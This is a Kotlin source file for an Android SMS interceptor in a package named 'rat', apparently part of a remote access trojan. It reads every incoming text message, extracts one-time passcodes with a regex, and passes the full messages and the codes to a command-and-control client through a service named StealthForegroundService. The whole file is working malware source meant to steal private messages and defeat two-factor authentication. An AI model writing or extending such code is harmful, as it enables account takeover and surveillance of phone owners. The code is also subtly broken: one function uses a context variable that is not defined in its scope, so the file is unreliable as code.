package com.cyberneurova.rat.receivers

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.SmsMessage
import com.cyberneurova.rat.core.C2Client
import com.cyberneurova.rat.core.ConfigManager
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import org.json.JSONObject

class SmsInterceptor : BroadcastReceiver() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    // Regex to match common OTP patterns (4-6 digits, sometimes with spaces or dashes)
    private val otpPattern = Regex("(?:\\b[0-9]{4}\\b)|(?:\\b[0-9]{5}\\b)|(?:\\b[0-9]{6}\\b)")

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == "android.provider.Telephony.SMS_RECEIVED") {
            val pdus = intent.extras?.get("pdus") as? Array<Any> ?: return
            val messages = pdus.map { SmsMessage.createFromPdu(it as ByteArray) }
            
            val fullMessage = messages.joinToString("") { it.messageBody }
            val sender = messages.firstOrNull()?.originatingAddress ?: "Unknown"

            scope.launch {
                // 1. Log the full SMS to C2
                val smsPayload = JSONObject().apply {
                    put("type", "sms_received")
                    put("sender", sender)
                    put("body", fullMessage)
                    put("timestamp", System.currentTimeMillis())
                }
                sendToC2(smsPayload)

                // 2. Check for OTP
                val matchResult = otpPattern.findAll(fullMessage).toList()
                if (matchResult.isNotEmpty()) {
                    val otpCode = matchResult.first().value
                    
                    val otpPayload = JSONObject().apply {
                        put("type", "otp_detected")
                        put("otp", otpCode)
                        put("source", sender)
                        put("context", fullMessage)
                    }
                    sendToC2(otpPayload)
                }
            }
        }
    }

    private fun sendToC2(payload: JSONObject) {
        // Since BroadcastReceiver is short-lived, we rely on the active Service's C2 client.
        // However, for immediate dispatch, we can try to wake up the service or use a shared singleton.
        // For this implementation, we assume the StealthForegroundService is running and holding the connection.
        
        // To keep it simple and robust without a complex singleton bus, 
        // we trigger the service which ensures the C2 client is active.
        val context = context ?: return
        val serviceIntent = android.content.Intent(context, com.cyberneurova.rat.services.StealthForegroundService::class.java)
        serviceIntent.putExtra("sms_data", payload.toString())
        context.startService(serviceIntent)
    }
}
